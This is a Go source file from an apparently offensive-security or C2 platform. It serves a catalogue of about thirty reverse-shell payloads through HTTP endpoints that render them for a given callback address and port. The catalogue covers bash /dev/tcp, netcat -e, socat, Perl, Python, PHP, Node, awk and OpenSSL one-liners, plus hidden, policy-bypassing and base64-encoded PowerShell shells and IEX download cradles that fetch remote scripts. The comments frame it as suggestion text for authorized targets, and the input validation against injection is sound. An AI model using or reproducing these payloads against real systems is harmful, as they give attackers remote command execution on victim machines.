package server

import (
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"net/http"
	"regexp"
	"strconv"
	"strings"
	"unicode/utf16"
)

// 反向 Shell 载荷目录。
//
// 纪律（照抄参考实现 AgenticPentest 的 revshell-presets）：
//   - 载荷文本由「校验过的回连地址 + 端口 + 目录内固定的 shell id」渲染；
//   - 不接受自由模板，也不把用户输入的片段拼进命令——否则这里就是一个命令注入面；
//   - 渲染结果是给授权目标的建议文本，平台自身不执行。
//
// 新增载荷只需在 payloadEntries 里加一条，渲染函数签名固定为 (ip, port)。

// payloadEntry 是目录里的一条。
type payloadEntry struct {
	ID        string
	Platforms []string
	Label     string
	Note      string
	Render    func(ip string, port int) string
}

// payloadPlatforms / payloadEncodings 是前端下拉的取值域。
var payloadPlatforms = []string{"linux", "windows"}
var payloadEncodings = []string{"none", "url", "base64"}

// macOS 不是可选目标系统：这里只列 linux / windows，与 C2 落地场景一致。
var unixPlatforms = []string{"linux"}
var winPlatforms = []string{"windows"}

// ipPattern 只允许主机名/地址形态的字符，杜绝把 shell 元字符带进模板。
var ipPattern = regexp.MustCompile(`^[A-Za-z0-9.:\[\]_-]{1,253}$`)

// psB64 把 PowerShell 脚本体转成 -EncodedCommand 需要的 UTF-16LE base64。
func psB64(script string) string {
	u := utf16.Encode([]rune(script))
	buf := make([]byte, 0, len(u)*2)
	for _, r := range u {
		buf = append(buf, byte(r), byte(r>>8))
	}
	return base64.StdEncoding.EncodeToString(buf)
}

// psBody 是 PowerShell 反弹 shell 的标准主体（参考实现同款）。
func psBody(ip string, port int) string {
	return `$client = New-Object System.Net.Sockets.TCPClient('` + ip + `',` + strconv.Itoa(port) + `);` +
		`$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};` +
		`while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;` +
		`$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);` +
		`$sendback = (iex $data 2>&1 | Out-String );` +
		`$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';` +
		`$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);` +
		`$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`
}

func p(ip string, port int) string { return strconv.Itoa(port) }

// payloadEntries 是目录本体。Linux/macOS 与 Windows 分组，顺序即前端展示顺序。
var payloadEntries = []payloadEntry{
	// ---- Linux / macOS ----
	{ID: "bash", Platforms: unixPlatforms, Label: "Bash -i",
		Render: func(ip string, port int) string { return "bash -i >& /dev/tcp/" + ip + "/" + p(ip, port) + " 0>&1" }},
	{ID: "bash196", Platforms: unixPlatforms, Label: "Bash 196",
		Render: func(ip string, port int) string {
			return "0<&196;exec 196<>/dev/tcp/" + ip + "/" + p(ip, port) + "; sh <&196 >&196 2>&196"
		}},
	{ID: "bashreadline", Platforms: unixPlatforms, Label: "Bash read line",
		Render: func(ip string, port int) string {
			return "exec 5<>/dev/tcp/" + ip + "/" + p(ip, port) + ";cat <&5 | while read line; do $line 2>&5 >&5; done"
		}},
	{ID: "zsh", Platforms: unixPlatforms, Label: "Zsh",
		Render: func(ip string, port int) string {
			return "zsh -c 'zmodload zsh/net/tcp && ztcp " + ip + " " + p(ip, port) + " && zsh >&$REPLY 2>&$REPLY 0>&$REPLY'"
		}},
	{ID: "ksh", Platforms: unixPlatforms, Label: "Ksh",
		Render: func(ip string, port int) string {
			return "ksh -c 'ksh > /dev/tcp/" + ip + "/" + p(ip, port) + " 2>&1 < /dev/tcp/" + ip + "/" + p(ip, port) + "'"
		}},
	{ID: "nc", Platforms: unixPlatforms, Label: "nc",
		Render: func(ip string, port int) string { return "nc " + ip + " " + p(ip, port) + " -e /bin/sh" }},
	{ID: "ncat", Platforms: unixPlatforms, Label: "ncat",
		Render: func(ip string, port int) string { return "ncat " + ip + " " + p(ip, port) + " -e /bin/sh" }},
	{ID: "ncatudp", Platforms: unixPlatforms, Label: "ncat UDP",
		Render: func(ip string, port int) string { return "ncat -u " + ip + " " + p(ip, port) + " -e /bin/sh" }},
	{ID: "busybox_nc", Platforms: unixPlatforms, Label: "BusyBox nc",
		Render: func(ip string, port int) string { return "busybox nc " + ip + " " + p(ip, port) + " -e /bin/sh" }},
	{ID: "socat", Platforms: unixPlatforms, Label: "socat",
		Render: func(ip string, port int) string {
			return "socat TCP:" + ip + ":" + p(ip, port) + " EXEC:/bin/sh,pty,stderr,setsid,sigint,sane"
		}},
	{ID: "perl", Platforms: unixPlatforms, Label: "Perl",
		Render: func(ip string, port int) string {
			return `perl -e 'use Socket;$i="` + ip + `";$p=` + p(ip, port) +
				`;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`
		}},
	{ID: "perl_no_sh", Platforms: unixPlatforms, Label: "Perl no /bin/sh",
		Render: func(ip string, port int) string {
			return `perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"` + ip + `:` + p(ip, port) +
				`");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'`
		}},
	{ID: "ruby", Platforms: unixPlatforms, Label: "Ruby",
		Render: func(ip string, port int) string {
			return `ruby -rsocket -e 'exit if fork;c=TCPSocket.new("` + ip + `","` + p(ip, port) +
				`");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'`
		}},
	{ID: "php_exec", Platforms: unixPlatforms, Label: "PHP exec",
		Render: func(ip string, port int) string {
			return `php -r '$sock=fsockopen("` + ip + `",` + p(ip, port) + `);exec("/bin/sh -i <&3 >&3 2>&3");'`
		}},
	{ID: "php_system", Platforms: unixPlatforms, Label: "PHP system",
		Render: func(ip string, port int) string {
			return `php -r '$sock=fsockopen("` + ip + `",` + p(ip, port) + `);system("/bin/sh -i <&3 >&3 2>&3");'`
		}},
	{ID: "php_popen", Platforms: unixPlatforms, Label: "PHP popen",
		Render: func(ip string, port int) string {
			return `php -r '$sock=fsockopen("` + ip + `",` + p(ip, port) + `);popen("/bin/sh -i <&3 >&3 2>&3","r");'`
		}},
	{ID: "python3", Platforms: unixPlatforms, Label: "Python 3",
		Render: func(ip string, port int) string {
			return `python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("` +
				ip + `",` + p(ip, port) + `));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'`
		}},
	{ID: "python3_pty", Platforms: unixPlatforms, Label: "Python 3 pty",
		Render: func(ip string, port int) string {
			return `python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("` + ip + `",` + p(ip, port) +
				`));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("/bin/bash")'`
		}},
	{ID: "python2", Platforms: unixPlatforms, Label: "Python 2",
		Render: func(ip string, port int) string {
			return `python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("` +
				ip + `",` + p(ip, port) + `));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'`
		}},
	{ID: "python2_pty", Platforms: unixPlatforms, Label: "Python 2 pty",
		Render: func(ip string, port int) string { return `python -c 'import pty; pty.spawn("/bin/sh")'` }},
	{ID: "lua", Platforms: unixPlatforms, Label: "Lua",
		Render: func(ip string, port int) string {
			return `lua -e "require('socket');require('os');t=socket.tcp();t:connect('` + ip + `','` + p(ip, port) +
				`');os.execute('/bin/sh -i <&3 >&3 2>&3');"`
		}},
	{ID: "nodejs", Platforms: unixPlatforms, Label: "Node.js",
		Render: func(ip string, port int) string {
			return `node -e 'var net=require("net"),cp=require("child_process"),sh=cp.spawn("/bin/sh",[]);var c=net.connect(` +
				p(ip, port) + `,"` + ip + `",function(){c.pipe(sh.stdin);sh.stdout.pipe(c);sh.stderr.pipe(c)});'`
		}},
	{ID: "awk", Platforms: unixPlatforms, Label: "Awk",
		Render: func(ip string, port int) string {
			return `awk 'BEGIN {s = "/inet/tcp/0/` + ip + `/` + p(ip, port) +
				`"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/null`
		}},
	{ID: "telnet", Platforms: unixPlatforms, Label: "Telnet",
		Render: func(ip string, port int) string {
			return "telnet " + ip + " " + p(ip, port) + " | /bin/sh | telnet " + ip + " " + p(ip, port)
		}},
	{ID: "openssl", Platforms: unixPlatforms, Label: "OpenSSL",
		Render: func(ip string, port int) string {
			return "mkfifo /tmp/s; /bin/sh -i < /tmp/s 2>&1 | openssl s_client -quiet -connect " +
				ip + ":" + p(ip, port) + " > /tmp/s; rm /tmp/s"
		}},
	{ID: "rustcat", Platforms: unixPlatforms, Label: "Rustcat",
		Render: func(ip string, port int) string { return "rccat " + ip + " " + p(ip, port) + " -r /bin/sh" }},
	{ID: "golang", Platforms: unixPlatforms, Label: "Go",
		Render: func(ip string, port int) string {
			return `echo 'package main;import"os/exec";import"net";func main(){c,_:=net.Dial("tcp","` + ip + `:` +
				p(ip, port) + `");cmd:=exec.Command("/bin/sh");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/t.go && go run /tmp/t.go && rm /tmp/t.go`
		}},

	// ---- Windows ----
	{ID: "ps_base64", Platforms: winPlatforms, Label: "PowerShell base64",
		Render: func(ip string, port int) string {
			return `powershell -NoP -NonI -W Hidden -Exec Bypass -EncodedCommand ` + psB64(psBody(ip, port))
		}},
	{ID: "ps_tcp", Platforms: winPlatforms, Label: "PowerShell TCP client",
		Render: func(ip string, port int) string {
			return `powershell -NoP -NonI -W Hidden -Exec Bypass -Command "` + psBody(ip, port) + `"`
		}},
	{ID: "ps_iex", Platforms: winPlatforms, Label: "PowerShell IEX download",
		Render: func(ip string, port int) string {
			return `powershell -NoP -NonI -W Hidden -Exec Bypass -Command "IEX (New-Object Net.WebClient).DownloadString('http://` +
				ip + `:` + p(ip, port) + `/a')"`
		}},
	{ID: "ps_nishang", Platforms: winPlatforms, Label: "PowerShell Nishang",
		Render: func(ip string, port int) string {
			return `powershell -NoP -NonI -W Hidden -Exec Bypass -Command "IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/samratashok/nishang/master/Shells/Invoke-PowerShellTcp.ps1');Invoke-PowerShellTcp -Reverse -IPAddress ` +
				ip + ` -Port ` + p(ip, port) + `"`
		}},
	{ID: "cmd_nc", Platforms: winPlatforms, Label: "cmd + nc.exe",
		Render: func(ip string, port int) string { return "nc.exe " + ip + " " + p(ip, port) + " -e cmd.exe" }},
	{ID: "cmd_powershell", Platforms: winPlatforms, Label: "cmd + PowerShell",
		Render: func(ip string, port int) string {
			return `powershell -c "$c=New-Object Net.Sockets.TCPClient('` + ip + `',` + p(ip, port) +
				`);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()"`
		}},
}

// payloadEntryOf 按 id 查目录项。
func payloadEntryOf(id string) (payloadEntry, bool) {
	for _, e := range payloadEntries {
		if e.ID == id {
			return e, true
		}
	}
	return payloadEntry{}, false
}

// payloadCatalogueDTO 是 GET /api/c2/payloads 的返回：只给元数据，不含渲染函数。
type payloadCatalogueDTO struct {
	Shells []struct {
		ID        string   `json:"id"`
		Platforms []string `json:"platforms"`
		Label     string   `json:"label"`
		Note      string   `json:"note,omitempty"`
	} `json:"shells"`
	Encodings []string `json:"encodings"`
	Platforms []string `json:"platforms"`
}

// c2PayloadCatalogue GET /api/c2/payloads —— 返回载荷目录（不含回连地址）。
func (s *Server) c2PayloadCatalogue(w http.ResponseWriter, r *http.Request) {
	out := payloadCatalogueDTO{Encodings: payloadEncodings, Platforms: payloadPlatforms}
	for _, e := range payloadEntries {
		out.Shells = append(out.Shells, struct {
			ID        string   `json:"id"`
			Platforms []string `json:"platforms"`
			Label     string   `json:"label"`
			Note      string   `json:"note,omitempty"`
		}{ID: e.ID, Platforms: e.Platforms, Label: e.Label, Note: e.Note})
	}
	writeJSON(w, 200, out)
}

// c2RenderPayload POST /api/c2/payloads/render —— 用校验过的 ip/port 渲染一条载荷。
//
// 请求体：{shell, ip, port, encoding, platform}
// 返回：{command, shell, label, encoding, platform}
//
// 这里刻意不接受「自定义模板」字段：模板来自目录，只有 ip/port 是变量，
// 且两者都过白名单校验。任何把用户字符串拼进命令的入口都是注入面。
func (s *Server) c2RenderPayload(w http.ResponseWriter, r *http.Request) {
	var req struct {
		Shell    string `json:"shell"`
		IP       string `json:"ip"`
		Port     int    `json:"port"`
		Encoding string `json:"encoding"`
		Platform string `json:"platform"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		writeErr(w, 400, "请求体解析失败："+err.Error())
		return
	}
	entry, ok := payloadEntryOf(strings.TrimSpace(req.Shell))
	if !ok {
		writeErr(w, 400, "未知的载荷类型")
		return
	}
	ip := strings.TrimSpace(req.IP)
	if !ipPattern.MatchString(ip) {
		writeErr(w, 400, "回连地址无效（只允许主机名/地址字符）")
		return
	}
	if req.Port < 1 || req.Port > 65535 {
		writeErr(w, 400, "端口号应为 1–65535")
		return
	}
	enc := req.Encoding
	if enc == "" {
		enc = "none"
	}
	if !containsStr(payloadEncodings, enc) {
		writeErr(w, 400, "编码方式无效")
		return
	}
	platform := req.Platform
	if platform == "" {
		platform = entry.Platforms[0]
	}
	if !containsStr(entry.Platforms, platform) {
		writeErr(w, 400, "该载荷不支持所选操作系统")
		return
	}

	raw := entry.Render(ip, req.Port)
	command := raw
	switch enc {
	case "url":
		command = urlEncode(raw)
	case "base64":
		if platform == "windows" {
			command = "powershell -NoP -NonI -W Hidden -Exec Bypass -EncodedCommand " +
				base64.StdEncoding.EncodeToString([]byte(raw))
		} else {
			command = base64.StdEncoding.EncodeToString([]byte(raw))
		}
	}
	writeJSON(w, 200, map[string]any{
		"command": command, "shell": entry.ID, "label": entry.Label,
		"encoding": enc, "platform": platform,
		// 明确声明：这只是建议文本，平台没有执行它。
		"executed": false,
	})
}

// urlEncode 只编码会破坏 URL 的字符，保持命令仍可读。
func urlEncode(s string) string {
	var b strings.Builder
	for i := 0; i < len(s); i++ {
		c := s[i]
		if isURLSafe(c) {
			b.WriteByte(c)
			continue
		}
		b.WriteString("%")
		b.WriteString(strings.ToUpper(hex.EncodeToString([]byte{c})))
	}
	return b.String()
}

func isURLSafe(c byte) bool {
	switch {
	case c >= 'a' && c <= 'z', c >= 'A' && c <= 'Z', c >= '0' && c <= '9':
		return true
	}
	return strings.IndexByte("-_.~", c) >= 0
}

func containsStr(list []string, v string) bool {
	for _, x := range list {
		if x == v {
			return true
		}
	}
	return false
}
